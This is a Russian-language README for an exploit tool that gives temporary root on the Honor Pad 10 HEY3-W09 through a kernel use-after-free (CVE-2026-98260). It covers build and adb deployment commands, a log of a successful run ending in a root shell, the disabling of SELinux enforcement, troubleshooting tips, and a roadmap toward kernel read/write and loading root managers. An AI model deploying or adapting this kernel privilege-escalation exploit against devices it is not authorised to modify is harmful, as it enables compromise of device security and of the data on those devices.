# HEY3-W09 temporary root (CVE-2026-98260)

Временный `uid=0` на **Honor Pad 10 (HEY3-W09)** без разблокировки загрузчика и без записи в разделы. Всё живёт в RAM: перезагрузка возвращает устройство в исходное состояние.

| | |
|---|---|
| Устройство | Honor Pad 10 HEY3-W09 (`HNHEY3-Q1`), Android 13, MagicOS `10.0.0.136C636E4R104P1` |
| Ядро | `5.15.194-android13-8-00038-g853eb7b6b965-ab15936612` (GKI, `user`, SELinux enforcing) |
| Уязвимость | CVE-2026-98260 — use-after-free в `posix-cpu-timers` при неудачном `execve` |
| Результат | `uid=0` в ADB-шелле, SELinux-контекст `u:r:shell:s0` |
| Загрузчик | остаётся заблокированным, разделы не изменяются |
| Время | ~1–2 с на попытку, обычно срабатывает с первой |

## Статус

- ✅ plant `cred->uid` → `uid=0` (проверено на устройстве 2026-12-13)
- ✅ `selinux_state.enforcing = 0` через zero-write (`./uid0 seltest`)
- 🚧 fake cred → `euid=0`, полный набор capabilities, `sid=kernel` (стадия `caps`)
- 🚧 late-load KernelSU / SukiSU / ReSukiSU в режиме **`WysseTemp`** — см. [docs/MANAGER.md](docs/MANAGER.md)

## Что это даёт и чего не даёт

Даёт: процесс с `uid=0`, `gid=0`, полными supplementary-группами, `setuid(0)` работает, можно читать/писать то, что разрешено домену `shell` (в частности tracefs, `/proc/<pid>/mem` своих процессов, `/data/local/tmp`).

Не даёт: `CAP_SYS_MODULE`/`CAP_SYS_ADMIN` в bounding set, kernel-домен, обход SELinux. Поэтому Magisk/KernelSU «из коробки» не заведутся — для них нужен отдельный примитив kernel R/W (см. roadmap). Постоянного рута нет by design.

## Требования

- Honor Pad 10 HEY3-W09 с указанной (или байт-в-байт совпадающей) сборкой ядра. На другой сборке нужен свой профиль — см. [docs/DEVICE.md](docs/DEVICE.md).
- Включённая отладка по USB, `adb shell` работает (uid 2000, домен `shell`).
- Android NDK r25+ (проверено на r27c) для сборки.
- Python 3 + `pyelftools` для пост-обработки ELF (`pip install pyelftools`).

## Сборка

```powershell
# Windows
$env:ANDROID_NDK_HOME = "C:\android-ndk-r27c"
.\build.ps1
```

```bash
# Linux / macOS / MSYS
export ANDROID_NDK_HOME=~/android-ndk-r27c
./build.sh
```

На выходе `out/uid0` — статический arm64-бинарник. Скрипт сборки сам вызывает `scripts/patch_tls.py`: bionic отказывается запускать статический бинарник, у которого `PT_TLS p_align < 64`, поэтому `p_align` принудительно ставится в `0x40`. **Патч обязателен после каждой пересборки.**

## Запуск

```powershell
.\scripts\deploy.ps1              # прогнать эксплойт, дождаться вердикта
.\scripts\deploy.ps1 -Arg shell   # прогнать и открыть uid=0 шелл
.\scripts\deploy.ps1 -Arg --check # только проверка профиля/tracefs, без триггера
```

Вручную:

```bash
adb push out/uid0 /data/local/tmp/cve98260/uid0
adb shell "chmod 755 /data/local/tmp/cve98260/uid0; cd /data/local/tmp/cve98260 && ./uid0"
```

Успешный прогон выглядит так (полный лог — [logs/2026-12-13-success.log](logs/2026-12-13-success.log)):

```
[base] round=0 made=2048 best=0xffffff7f80000000 count=2021
[base] timer_site=0xffffffdd5407e288 slide=0x1d4be00000
[cred] attempt=0 child=8605 R=0xffffff8006b2dcc0 site=0xffffffdd53f8a6dc
[+] plant1 V=0xffffff801553a528 pfn=0x9553a slab_own=31/32
[+] plant1 spray open on kill after 175ms
[+] plant1 zombie code=2 status=9 after 178ms
[+] plant1 free_seen=1 hit=1
[+] plant1 reaped status=0x9
[child] woke uid=0 euid=2000
[child] setuid(0)=0 errno=0 resuid=0/0/2000
uid=0(root) gid=0(root) ... context=u:r:shell:s0
u:r:shell:s0 ROOT_SHELL_OK
```

Каждый запуск — новый прогон эксплойта; шелл живёт только в рамках процесса.

## Если не сработало

- `hit=0` — страница `k_itimer` была занята чужим аллокатором до старта спрея. Перезапустить (спрей включается по сигналу киллера, за ~3 мс до появления зомби).
- `PARKED=1` — зомби удержан, `exec_update_lock` не отпущен; повторный прогон в этой загрузке бессмысленен, **нужен `adb reboot`**.
- Ошибка `no matching kernel profile` / `precheck` не проходит — ядро не совпадает с профилем.

## Документация

- [docs/WRITEUP.md](docs/WRITEUP.md) — как устроен эксплойт и что пришлось адаптировать под 5.15.
- [docs/DEVICE.md](docs/DEVICE.md) — реквизиты устройства, профиль ядра, как снять профиль для другой сборки.
- [docs/ROADMAP.md](docs/ROADMAP.md) — kernel R/W и поддержка менеджеров рута.
- [docs/MANAGER.md](docs/MANAGER.md) — сборка LKM через GitHub Actions и late-load KernelSU.

## Благодарности

Эксплойт-примитив и исходный проект: **CVE-2026-98260** by [woshigenm](https://github.com/) (MIT). Профиль ядра посчитан по публичному GKI-артефакту `ab15936612`, ядро AOSP — GPL-2.0.

## Лицензия

MIT — см. [LICENSE](LICENSE) и [THIRD_PARTY_NOTICES.md](THIRD_PARTY_NOTICES.md).
